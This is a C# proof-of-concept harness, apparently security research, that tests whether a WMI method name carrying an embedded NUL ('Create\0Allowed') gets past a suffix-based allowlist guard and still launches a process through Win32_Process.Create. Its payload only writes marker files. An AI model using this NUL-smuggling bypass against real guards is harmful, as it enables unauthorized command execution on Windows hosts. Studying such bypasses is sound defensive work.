using System.Globalization;
using System.Management;

static bool Guard(string methodName) => methodName.EndsWith("Allowed", StringComparison.Ordinal);

static bool WaitForFile(string path, int timeoutMs = 3000)
{
    var sw = System.Diagnostics.Stopwatch.StartNew();
    while (sw.ElapsedMilliseconds < timeoutMs)
    {
        if (File.Exists(path)) return true;
        Thread.Sleep(50);
    }
    return File.Exists(path);
}

string rid = System.Runtime.InteropServices.RuntimeInformation.RuntimeIdentifier;
Console.WriteLine($"RUNTIME={Environment.Version} RID={rid}");
string temp = Path.Combine(Path.GetTempPath(), "eop-wmi-method-" + Guid.NewGuid().ToString("N"));
Directory.CreateDirectory(temp);

int rounds = 10;
int controlCreated = 0, controlFailed = 0;
int attackGuardPass = 0, attackGetParams = 0, attackInvoked = 0, attackReturnZero = 0, attackMarkerCount = 0, attackError = 0;
int plainAttackGuardRejected = 0;

for (int i = 0; i < rounds; i++)
{
    var cls = new ManagementClass("Win32_Process");
    string controlMarker = Path.Combine(temp, $"control-{i}.txt");
    string attackMarkerPath = Path.Combine(temp, $"attack-{i}.txt");
    string controlMethod = "Create";
    string attackMethod = "Create\0Allowed";
    Console.WriteLine($"ROUND={i} CONTROL_GUARD={Guard(controlMethod)} ATTACK_GUARD={Guard(attackMethod)} ATTACK_HAS_NUL={attackMethod.Contains('\0')}");

    // Direct (unguarded) baseline: WMI can invoke Win32_Process.Create and the marker gets created.
    try
    {
        var inParams = cls.GetMethodParameters(controlMethod);
        inParams["CommandLine"] = "cmd.exe /c echo CONTROL_EXEC > \"" + controlMarker + "\"";
        var outParams = cls.InvokeMethod(controlMethod, inParams, null!);
        var rv = outParams?["ReturnValue"];
        if (WaitForFile(controlMarker) && rv is not null && Convert.ToInt32(rv.ToString(), CultureInfo.InvariantCulture) == 0) controlCreated++;
        else { controlFailed++; Console.WriteLine($"CONTROL_RESULT ReturnValue={rv} marker={File.Exists(controlMarker)}"); }
    }
    catch (Exception ex)
    {
        controlFailed++;
        Console.WriteLine($"CONTROL_ERROR {ex.GetType().Name}:{ex.Message}");
    }

    // Guarded attack: method name carries both the dangerous prefix and the allowed suffix.
    if (!Guard(attackMethod)) { attackError++; continue; }
    attackGuardPass++;
    if (Guard("Create")) plainAttackGuardRejected++;

    try
    {
        var inParams = cls.GetMethodParameters(attackMethod);
        if (inParams is not null) attackGetParams++;
        Console.WriteLine($"ATTACK_PARAMS_COUNT={inParams?.Properties.Count ?? -1} HAS_COMMANDLINE={(inParams?.Properties["CommandLine"] is not null)}");
        inParams!["CommandLine"] = "cmd.exe /c echo ATTACK_EXEC > \"" + attackMarkerPath + "\"";
        var outParams = cls.InvokeMethod(attackMethod, inParams, null!);
        attackInvoked++;
        var rv = outParams?["ReturnValue"];
        if (rv is not null && Convert.ToInt32(rv.ToString(), CultureInfo.InvariantCulture) == 0) attackReturnZero++;
        if (WaitForFile(attackMarkerPath)) attackMarkerCount++;
        Console.WriteLine($"ATTACK_RESULT ReturnValue={rv} marker={File.Exists(attackMarkerPath)}");
    }
    catch (Exception ex)
    {
        attackError++;
        Console.WriteLine($"ATTACK_ERROR {ex.GetType().Name}:{ex.Message}");
    }
}

Console.WriteLine($"SUMMARY runtime={Environment.Version} rounds={rounds} controlCreated={controlCreated} controlFailed={controlFailed} attackGuardPass={attackGuardPass} attackGetParams={attackGetParams} attackInvoked={attackInvoked} attackReturnZero={attackReturnZero} attackMarkerCreated={attackMarkerCount} attackError={attackError} plainCreateGuardRejected={plainAttackGuardRejected}");
try { Directory.Delete(temp, true); } catch { }
